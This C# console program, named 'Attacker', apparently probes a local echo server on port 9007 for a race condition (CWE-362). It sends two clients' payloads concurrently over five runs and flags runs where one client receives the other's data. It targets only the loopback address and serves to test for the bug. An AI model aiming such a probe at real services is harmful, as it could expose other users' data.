using System;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading.Tasks;

namespace Attacker
{
    class Attacker
    {
        const int Port = 9007, TotalRuns = 5;
        const string IdA = "ClientA", PayloadA = "SECRET_PAYLOAD_CLIENTA";
        const string IdB = "ClientB", PayloadB = "INNOCENT_PAYLOAD_CLIENTB";
        const string ExpectedA = $"Echo for {IdA}: {PayloadA}";
        const string ExpectedB = $"Echo for {IdB}: {PayloadB}";

        static async Task Main()
        {
            Console.WriteLine("Attacker Client Started (Concurrent Harness)...\n");
            await Task.Delay(500);
            Console.WriteLine($"[+] Running {TotalRuns} iterations against 127.0.0.1:{Port}...\n");

            int hits = 0;

            for (int run = 1; run <= TotalRuns; run++)
            {
                string[] res = await Task.WhenAll(
                    Task.Run(() => SendAsync(IdA, PayloadA)),
                    Task.Run(() => SendAsync(IdB, PayloadB)));

                string respA = res[0], respB = res[1];
                bool hitA = respA != "<EMPTY>" && respA != ExpectedA;
                bool hitB = respB != "<EMPTY>" && respB != ExpectedB;

                if (hitA || hitB)
                {
                    hits++;
                    PrintLine($"[Run #{run}] [VULN | CWE-362] Race condition detected!", isRed: true);
                    PrintLine($"  {IdA}: {respA}", isRed: hitA);
                    PrintLine($"  {IdB}: {respB}\n", isRed: hitB);
                }
                else
                {
                    Console.WriteLine($"[Run #{run}] OK");
                    Console.WriteLine($"  {IdA}: {respA}");
                    Console.WriteLine($"  {IdB}: {respB}\n");
                }

                await Task.Delay(50);
            }

            Console.WriteLine($"[+] Finished: {hits}/{TotalRuns} runs vulnerable.");
            Console.ReadLine();
        }

        static void PrintLine(string text, bool isRed)
        {
            if (isRed) Console.ForegroundColor = ConsoleColor.Red;
            Console.WriteLine(text);
            if (isRed) Console.ResetColor();
        }

        static async Task<string> SendAsync(string id, string payload)
        {
            using var s = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
            await s.ConnectAsync(IPAddress.Loopback, Port);
            await s.SendAsync(Encoding.UTF8.GetBytes($"{id}|{payload}\n"), SocketFlags.None);

            var buf = new byte[1024];
            int n = await s.ReceiveAsync(buf, SocketFlags.None);
            return n == 0 ? "<EMPTY>" : Encoding.UTF8.GetString(buf, 0, n).Trim();
        }
    }
}